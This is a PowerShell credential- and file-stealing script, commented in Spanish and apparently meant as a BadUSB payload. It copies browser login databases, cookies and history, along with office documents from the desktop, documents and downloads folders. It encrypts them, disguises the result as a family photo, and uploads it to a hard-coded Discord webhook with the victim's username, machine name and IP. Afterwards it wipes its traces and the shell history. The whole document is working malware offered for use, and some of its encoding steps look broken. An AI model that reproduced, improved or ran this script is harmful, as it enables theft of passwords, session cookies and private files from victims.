# BadUSB Pro Micro 2025 - Full Loot + AES-256 + Discord Webhook
$ErrorActionPreference = 'SilentlyContinue'

# === TU WEBHOOK DE DISCORD (cámbialo por el tuyo) ===
$webhook = "https://discordapp.com/api/webhooks/1442445590007910530/8_3sekG7Y1lE6JOIPCgbB_aeTeknopqs4Pc6yxbRN8_zLXTz-JlRQwbI3KzcKRRr2hOM"

$pass = "878n0t132"                     # Contraseña del AES
$zip  = "$env:TEMP\loot_tmp.zip"
$aes  = "$env:TEMP\tmp.aes"
$final = "$env:TEMP\foto_familia_$env:USERNAME.png"   # Disfrazado de foto

# --- Robar datos de navegadores ---
$paths = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default",
    "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default",
    "$env:APPDATA\Opera Software\Opera Stable",
    "$env:APPDATA\Opera Software\Opera GX",
    "$env:LOCALAPPDATA\Opera Software\Opera Stable"
)
foreach($p in $paths){ if(Test-Path $p){
    Copy-Item "$p\Login Data"   "$env:TEMP\" -Force 2>$null
    Copy-Item "$p\Cookies"      "$env:TEMP\" -Force 2>$null
    Copy-Item "$p\Web Data"     "$env:TEMP\" -Force 2>$null
    Copy-Item "$p\History"      "$env:TEMP\" -Force 2>$null
}}

# Firefox
Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles\*.default*" -Directory | ForEach-Object {
    Copy-Item "$($_.FullName)\logins.json"    "$env:TEMP\" -Force 2>$null
    Copy-Item "$($_.FullName)\cookies.sqlite" "$env:TEMP\" -Force 2>$null
}

# --- Documentos ---
Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads" -Recurse -File -Include *.doc,*.docx,*.pdf,*.txt,*.xls*,*.ppt*,*.rtf,*.csv -ErrorAction SilentlyContinue | Compress-Archive -DestinationPath $zip -Update

# --- Encriptar todo con AES-256 ---
$key = [System.Text.Encoding]::UTF8.GetBytes(($pass + $pass).Substring(0,32))
$files = Get-ChildItem "$env:TEMP" -Include loot_tmp.zip,Login*,Cookies,Web*,History,logins.json,cookies.sqlite
$data = foreach($f in $files){ [IO.File]::ReadAllBytes($f.FullName); Remove-Item $f.FullName -Force }
$all = $data -join ''
$aesManaged = [System.Security.Cryptography.Aes]::Create()
$aesManaged.Key = $key
$aesManaged.GenerateIV()
$encryptor = $aesManaged.CreateEncryptor()
$encrypted = $encryptor.TransformFinalBlock([byte[]]$all,0,$all.Length)
[IO.File]::WriteAllBytes($final, $aesManaged.IV + $encrypted)

# --- Subir a Discord (disfrazado de foto) ---
$json = @{ content = "@everyone **NUEVO LOOT**`n**Víctima:** $env:USERNAME`n**PC:** $env:COMPUTERNAME`n**Fecha:** $(Get-Date -f 'dd/MM/yyyy HH:mm')`n**IP:** $(Invoke-RestMethod http://ifconfig.me 2>$null)"; username = "BadUSB Ghost"; avatar_url = "https://i.imgur.com/8z3KXvM.png" } | ConvertTo-Json

$boundary = [guid]::NewGuid()
$body = "--$boundary`r`nContent-Disposition: form-data; name=`"payload_json`"`r`n`r`n$json`r`n--$boundary`r`nContent-Disposition: form-data; name=`"file`"; filename=`"foto_familia_$env:USERNAME.png`"`r`nContent-Type: image/png`r`n`r`n"
$footer = "`r`n--$boundary--"
$full = $body + [char[]][IO.File]::ReadAllBytes($final) + $footer
Invoke-RestMethod -Uri $webhook -Method Post -Body $full -ContentType "multipart/form-data; boundary=$boundary"

# --- Borrar todo rastro ---
Remove-Item $zip,$aes,$final,"$env:TEMP\s.ps1" -Force -ErrorAction SilentlyContinue
Clear-History; if(Get-Module PSReadline){Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue}


